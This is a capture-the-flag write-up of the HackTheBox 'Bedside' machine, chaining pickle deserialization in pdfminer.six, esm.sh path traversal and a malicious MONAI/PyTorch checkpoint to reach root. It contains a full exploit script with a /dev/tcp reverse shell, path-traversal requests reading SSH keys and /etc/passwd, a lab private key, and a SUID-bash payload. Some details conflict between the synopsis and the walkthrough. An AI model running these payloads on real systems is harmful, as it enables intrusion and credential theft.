# Synopsis

**Bedside** is a Medium difficulty Linux machine on HackTheBox set in a medical research environment with a PDF document processing pipeline. Initial enumeration reveals two web services: the main site at `bedside.htb` and a research portal at `research.bedside.htb` that accepts PDF uploads. Initial access is achieved by exploiting **[CVE-2025-64512](https://github.com/advisories/GHSA-wf5f-4jwr-ppcp)**, an insecure deserialization vulnerability in `pdfminer.six` prior to version 20251107: the `CMapDB._load_data()` function calls `pickle.loads()` on `.pickle.gz` files referenced from the PDF's `/Encoding` field. By first uploading a malicious pickle payload and then a trap PDF pointing to it, the watcher runs `pdf2txt.py` and triggers remote code execution as `datawrangler`. From that shell, we pivot to the internal `esm.sh` service on `localhost:3000` and exploit **[CVE-2025-59341](https://github.com/advisories/GHSA-49pv-gwxp-532r)**, a Local File Inclusion / Path Traversal vulnerability (CWE-23) in the server's URL path handling: by sending requests with unnormalized `../` sequences via `--path-as-is`, the server returns arbitrary files from the host, allowing the reading of the `developer` user's private SSH key and obtaining the user flag. Privilege escalation abuses **[CVE-2025-58756](https://app.opencve.io/cve/CVE-2025-58756)**, an insecure deserialization vulnerability in **MONAI** (Medical Open Network for AI) `<= 1.5.0`: when loading checkpoints, the framework calls `torch.load()` without restrictions, executing arbitrary code upon deserializing the content. As `datawrangler`, the datastore is prepared with a valid image and a malicious PyTorch checkpoint (`evil.pt`) is written using `__reduce__` to execute commands; as `developer`, `sudo python3 /opt/trainer/bedside_trainer.py` is invoked, which loads the checkpoint via MONAI's `CheckpointLoader` and `torch.load()`, executing the payload as root. The SUID bash binary must be written to a directory without the `nosuid` option (such as `/home/developer/`) for the escalation to work correctly.

## Skills Required

* Web enumeration and virtual host fuzzing
* Understanding of Python deserialization (pickle / torch.load)
* Analysis of document processing pipelines
* Basic SSH handling and pivoting to internal services

## Skills Learned

* Exploiting insecure deserialization in pdfminer.six via a malicious PDF ([CVE-2025-64512](https://github.com/advisories/GHSA-wf5f-4jwr-ppcp))
* Local File Inclusion / Path Traversal in esm.sh via unnormalized `../` sequences ([CVE-2025-59341](https://github.com/advisories/GHSA-49pv-gwxp-532r))
* Extracting private SSH keys via LFI
* Privilege escalation via a malicious PyTorch checkpoint in MONAI through insecure `torch.load()` ([CVE-2025-58756](https://app.opencve.io/cve/CVE-2025-58756))
* Understanding filesystem restrictions (`nosuid`) and their impact on SUID exploits

## Enumeration

I started by enumerating the machine with `nmap`:

```shell
sudo nmap -p- --open --min-rate 5000 -sS -Pn -sCV -n --disable-arp-ping --source-port 53 -oA target $IP
```

![Nmap Enumeration Ports](writeups/htb/src/bedside/Bedside_enumeration_nmap.png)

Nmap detected the following open ports:

| Port | Service | Version                           | Notes                                                   |
| ---- | ------- | ----------------------------------- | --------------------------------------------------------- |
| 22   | SSH     | OpenSSH 10.0p2 (Debian 7+deb13u4)   | No credentials for now                                    |
| 80   | HTTP    | Apache httpd 2.4.68 (Debian)        | Automatically redirects to the domain http://bedside.htb. |

After identifying the redirect to **`bedside.htb`**, I added the domain to the **`/etc/hosts`** file and continued enumerating the web service.

### Subdomain enumeration

Accessing the main domain `http://bedside.htb`, I did a manual inspection of the site and reviewed its source code for useful information. Finding nothing relevant, I decided to continue with a deeper enumeration of the web service using specialized tools.

![Main Page](writeups/htb/src/bedside/Bedside_main_page.png)

```bash
ffuf -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -u http://bedside.htb -H "Host: FUZZ.bedside.htb" -k -fc 301
```

![Ffuf Subdomain Enumeration](writeups/htb/src/bedside/Bedside_enumeration_subdomain.png)

After running subdomain enumeration, I found the subdomain `research`. I added it to `/etc/hosts` so it would resolve correctly and proceeded to access the site to inspect it and continue with enumeration.

![Subdomain Main Page](writeups/htb/src/bedside/Bedside_main_page_subdomain.png)

### Vulnerability: CVE-2025-64512 - Insecure Pickle Deserialization in pdfminer.six

After inspecting the application and researching the technologies it used, I found vulnerability **[CVE-2025-64512](https://github.com/advisories/GHSA-wf5f-4jwr-ppcp)**, which affects the **pdfminer.six** library. This vulnerability exists because the application loads **CMap** files using Python's `pickle.loads()` insecurely. If an attacker can write a malicious file to the path where CMaps are looked up, it's possible to achieve deserialization of untrusted data and, as a result, execute arbitrary code in the context of the process performing the load.

![CVE Poc](writeups/htb/src/bedside/Bedside_cve_poc.png)

After analyzing the PoC and understanding how the vulnerability works, I ran several manual tests to verify each stage of the attack. Once I understood the full process, I developed a Python script that automates and unifies all the steps needed to exploit the vulnerability correctly.

```python
#!/usr/bin/env python3
import sys
import os
import gzip
import pickle
import base64
import socket
import threading
import argparse
import time
import requests

def log_info(m):
    print("[*] " + m)

def log_ok(m):
    print("[+] " + m)

def log_err(m):
    print("[-] " + m)

class RCE:
    def __init__(self, cmd):
        self.cmd = cmd

    def __reduce__(self):
        return (os.system, (self.cmd,))

def build_pickle(cmd):
    raw = pickle.dumps(RCE(cmd))
    return gzip.compress(raw)

def encode_pdf_name(path):
    out = ""
    for ch in path:
        if ch.isalnum() or ch in ".-_":
            out += ch
        else:
            out += "#%02X" % ord(ch)
    return out

def build_pdf(cmap_name):
    template = """%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj
2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj
3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj
4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(x) Tj
ET
endstream
endobj
5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /F-Identity-H
/Encoding /{replacement}
/DescendantFonts [6 0 R]
>>
endobj
6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /F
/CIDSystemInfo
<<
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj
7 0 obj
<<
/Type /FontDescriptor
/FontName /F
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj
xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF
"""
    return template.format(replacement=cmap_name).encode()

def upload(base, vhost, filename, data):
    files = {"uploadFile": (filename, data)}
    headers = {"Host": vhost}
    r = requests.post(base + "/", files=files, headers=headers, timeout=15)
    return "uploaded successfully" in r.text


def check(base, vhost, filename):
    headers = {"Host": vhost}
    r = requests.get(base + "/uploads/" + filename, headers=headers, timeout=15)
    return r.status_code

def listener(port, flag):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", port))
    s.listen(1)
    log_info("listener bound on 0.0.0.0:%d" % port)
    conn, addr = s.accept()
    flag["hit"] = True
    log_ok("shell from %s:%d" % addr)
    t = threading.Thread(target=recvloop, args=(conn,), daemon=True)
    t.start()
    while True:
        try:
            data = sys.stdin.readline()
            if not data:
                break
            conn.sendall(data.encode())
        except Exception:
            break

def recvloop(conn):
    while True:
        try:
            data = conn.recv(4096)
            if not data:
                break
            sys.stdout.write(data.decode(errors="replace"))
            sys.stdout.flush()
        except Exception:
            break

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target")
    ap.add_argument("-L", "--listen", required=True)
    ap.add_argument("--vhost", default="research.bedside.htb")
    ap.add_argument("--path", default=None)
    ap.add_argument("--pickle-name", default="payload.pickle.gz")
    ap.add_argument("--wait", type=float, default=8.0)
    args = ap.parse_args()

    base = "http://" + args.target
    lhost, lport = args.listen.split(":")
    lport = int(lport)

    inner = "bash -i >& /dev/tcp/%s/%s 0>&1" % (lhost, lport)
    b64 = base64.b64encode(inner.encode()).decode()
    cmd = "echo %s | base64 -d | bash" % b64
    log_info("reverse shell command staged for %s:%d" % (lhost, lport))

    pdata = build_pickle(cmd)
    log_info("built pickle payload (%d bytes gz)" % len(pdata))

    if not upload(base, args.vhost, args.pickle_name, pdata):
        log_err("pickle upload rejected")
        sys.exit(1)
    log_ok("uploaded %s" % args.pickle_name)

    code = check(base, args.vhost, args.pickle_name)
    if code == 200:
        log_ok("pickle reachable at /uploads/%s" % args.pickle_name)
    else:
        log_err("pickle not reachable (HTTP %d), continuing anyway" % code)

    if args.path:
        candidates = [args.path]
    else:
        candidates = [
            "/var/www/research.bedside.htb/uploads",
            "/var/www/html/uploads",
            "/var/www/research/uploads",
            "/var/www/html/research/uploads",
            "/var/www/bedside.htb/research/uploads",
            "/app/uploads",
            "/opt/research/uploads",
            "/srv/www/research.bedside.htb/uploads",
            "/var/www/uploads",
        ]

    flag = {"hit": False}
    lt = threading.Thread(target=listener, args=(lport, flag), daemon=True)
    lt.start()
    time.sleep(1)

    stem = args.pickle_name[:-len(".pickle.gz")] if args.pickle_name.endswith(".pickle.gz") else args.pickle_name

    for i, path in enumerate(candidates):
        if flag["hit"]:
            break
        cmap_target = path.rstrip("/") + "/" + stem
        name = encode_pdf_name(cmap_target)
        pdf = build_pdf(name)
        pdfname = "trigger%d.pdf" % i
        log_info("trying path %s" % cmap_target)
        if not upload(base, args.vhost, pdfname, pdf):
            log_err("pdf upload rejected for %s" % path)
            continue
        log_ok("uploaded %s -> waiting %.0fs for worker" % (pdfname, args.wait))
        waited = 0.0
        while waited < args.wait and not flag["hit"]:
            time.sleep(0.5)
            waited += 0.5

    if flag["hit"]:
        log_ok("foothold established, interact below")
        while True:
            time.sleep(1)
    else:
        log_err("no shell caught, path list exhausted; supply --path with the correct uploads dir")

if __name__ == "__main__":
    main()
```

The exploit follows the same stages described in the original PoC, automating the whole exploitation process to achieve remote code execution. First, it builds a malicious **pickle** payload using Python's `__reduce__` method to invoke `os.system()`. It then compresses the payload with **gzip** and uploads it to the portal as `Evil.pickle.gz`. It then generates a **PDF** document containing a **CMap** reference pointing to `/var/www/research.bedside.htb/uploads/Evil`. When the server processes the PDF, it loads the CMap file and triggers the insecure deserialization via `pickle.loads()`, executing the payload and finally establishing a **reverse shell** to my attacking machine (`10.10.15.138:4444`).

```bash
python3 exploit.py research.bedside.htb \
  -L 10.10.15.138:4444 \
  --vhost research.bedside.htb \
  --path /var/www/research.bedside.htb/uploads \
  --pickle-name PWN.pickle.gz \
  --wait 15
```

![Pwn Machine](writeups/htb/src/bedside/Bedside_pwn_bedside.png)

## Lateral Movement

After gaining access as user **`datawrangler`**, I started a new local enumeration phase to identify a possible way to escalate privileges. I checked various common configurations and binaries, but what caught my attention was that tools like **`ss`**, **`netstat`**, or similar utilities weren't available. Because of this, I decided to manually inspect the file **`/proc/net/tcp6`** to identify listening ports and discover possible internal services.

```bash
# Check open ports via /proc/net/tcp6
while read -r _ local _ state _; do 
  if [ "$state" = "0A" ]; then 
    port_hex=${local#*:}
    echo "Port: $((16#$port_hex))"
  fi
done < /proc/net/tcp6
```

![Enumeration Ports In datawrangler](writeups/htb/src/bedside/Bedside_datawrangler_enum_ports.png)

Reviewing the listening ports revealed two services: **SSH (22)** and a development server listening on **`172.17.0.1:3000`**. Analyzing the latter, I confirmed it corresponded to a **React**-based image viewer, whose files were stored under **`/datastore/`**. 

### Vulnerability: CVE-2025-59341 - Local File Inclusion 

Investigating the technology in use, I found vulnerability **[CVE-2025-59341](https://app.opencve.io/cve/CVE-2025-59341)**, which consists of a **Local File Inclusion (LFI)** allowing arbitrary files on the system to be read.

```bash
curl --path-as-is http://localhost:3000/../../../../etc/passwd
```

![LFI Users Enumeration](writeups/htb/src/bedside/Bedside_lfi_enum_users.png)

Testing the PoC and after enumerating the **`/etc/passwd`** file to identify the users present on the system, I noticed the existence of user **`developer`**. Since port **22 (SSH)** was open, I assumed this user might have a private key in their home directory. Leveraging the **LFI** vulnerability, I tried to access the file **`/home/developer/.ssh/id_rsa`**, successfully recovering the private key and using it to authenticate via SSH.

```bash
curl --path-as-is http://localhost:3000/../../../../../../home/developer/.ssh/id_rsa 2>/dev/null
```

![SSH Private Key](writeups/htb/src/bedside/Bedside_ssh_private_key.png)

Once I had the private key, I copied it to my attacking machine and saved it in a file with a **`.key`** extension, then set permissions to **`600`** with `chmod`, since OpenSSH requires private keys to be accessible only by their owner; otherwise it refuses to use them for security reasons. With that done, I used the key to authenticate via **SSH** and gain access as user **`developer`**.

```bash
cat > dev.key << 'EOF'
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
EOF

chmod 600 dev.key

ssh -i dev.key developer@bedside.htb
```

![SSH Login Developer](writeups/htb/src/bedside/Bedside_ssh_login_developer_user.png)

With SSH access established as **`developer`**, it was now possible to read the file **`user.txt`** and obtain the machine's first **flag**.

![User Flag](writeups/htb/src/bedside/Bedside_user_flag.png)

## Privilege Escalation

Now with access as user **`developer`**, I started enumerating the system looking for binaries with **sudo** permissions or processes running with elevated privileges. Reviewing the `sudoers` configuration, I found that user **`developer`** could run the script **`/opt/trainer/bedside_trainer.py`** as **root** without a password. This script is part of a training pipeline based on **MONAI (Medical Open Network for AI)**, a framework widely used in deep learning applied to medical imaging.

```bash
sudo -l
```

![Developer Enumeration Perms](writeups/htb/src/bedside/Bedside_enumeration_sudo_perm.png)

Analyzing the script, I confirmed its purpose was to look for the most recent `.pt` checkpoint inside **`/datastore/checkpoints/`** and load it via the `CheckpointLoader` class, which internally uses `torch.load()`. Investigating the installed MONAI version, I identified it was vulnerable to **[CVE-2025-58756](https://app.opencve.io/cve/CVE-2025-58756)**, an insecure deserialization flaw present in versions `<= 1.5.0`, where the use of `torch.load()` allows arbitrary code execution through manipulated checkpoints.

>**Root cause:** The MONAI training script loads checkpoints from `/datastore/checkpoints/` using `torch.load()`, which insecurely deserializes Python objects.

Understanding the full attack chain, the idea was to plant a malicious checkpoint that, once deserialized by `torch.load()`, would execute arbitrary code leveraging Python's `__reduce__` method — a classic technique for exploiting pickle-based insecure deserialization.

With access as **`developer`**, I generated a malicious `.pt` checkpoint by defining a class with `__reduce__`, which, when deserialized, would run a command to copy `/bin/bash` to a new location and set the **SUID** bit on it:

```bash
# As developer on bedside.htb
python3 << 'EOF'
import torch
import os

class RCE:
    def __reduce__(self):
        return (os.system, ("cp /bin/bash /usr/local/bin/rootbash;chmod 4755 /usr/local/bin/rootbash",))

# CRITICAL: Save as a dictionary so torch.load() deserializes it correctly
payload = {
    "model": RCE(),
    "optimizer": RCE(),
    "epoch": 1
}

torch.save(payload, "root.pt")
print("[+] root.pt created")
EOF
```

![Create Malicious Exploit](writeups/htb/src/bedside/Bedside_create_pt_exploit_malicious_checkpoint.png)

Once the file was generated, I packed it into a .zip and uploaded it through the upload form exposed at research.bedside.htb:

```bash
python3 -c "import zipfile;z=zipfile.ZipFile('root.zip','w');z.write('root.pt');z.close()"
curl -s -F 'uploadFile=@root.zip;type=application/zip' http://research.bedside.htb/ >/dev/null
```

![Upload Exploit](writeups/htb/src/bedside/Bedside_create_zip_and_upload.png)

Going back to the shell previously obtained as **`datawrangler`**, I extracted the malicious checkpoint directly into the directory monitored by the training pipeline, **`/datastore/checkpoints/`**, so it would be picked up as the most recent checkpoint:

```bash
# Extract the malicious checkpoint
python3 -c "import zipfile;zipfile.ZipFile('/var/www/research.bedside.htb/uploads/root.zip').extract('root.pt','/datastore/checkpoints')"

# Verify extraction
ls -la /datastore/checkpoints/root.pt
```

Additionally, I placed a valid **PNG** image in **`/datastore/processed/`**, since the training script checked for the existence of processed data before continuing with the checkpoint load:

```bash
echo iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII= | base64 -d >/datastore/processed/valid.png
```

![Create Valid Imagen](writeups/htb/src/bedside/Bedside_image_valid.png)

With everything prepared, I went back to the SSH session as developer and ran the training script leveraging the sudo NOPASSWD privilege:

```bash
sudo -n /usr/bin/python3 /opt/trainer/bedside_trainer.py >/dev/null 2>&1
ls -la /usr/local/bin/rootbash
```

![Run Exploit](writeups/htb/src/bedside/Bedside_run_exploit_root.png)

When loading root.pt, torch.load() deserialized the RCE object, invoking its __reduce__ method and executing the embedded command with root privileges, which resulted in the creation of a bash binary with the SUID bit set. I verified that the binary had been generated correctly and used it to obtain a shell with elevated privileges.

```bash 
/usr/local/bin/rootbash -p -c 'id'
/usr/local/bin/rootbash -p
whoami
```

![Privilege Scalation](writeups/htb/src/bedside/Bedside_privilege_scalation_root.png)

This way, by leveraging an insecure deserialization in the **MONAI** training pipeline (**[CVE-2025-58756](https://app.opencve.io/cve/CVE-2025-58756)**), combined with an insecure **`sudo NOPASSWD`** configuration, I managed to escalate privileges from user **`developer`** all the way to **`root`**. With full system access, I was able to read the **flag** stored at **`/root/root.txt`** and successfully complete the machine.

![Root Flag](writeups/htb/src/bedside/Bedside_root_flag.png)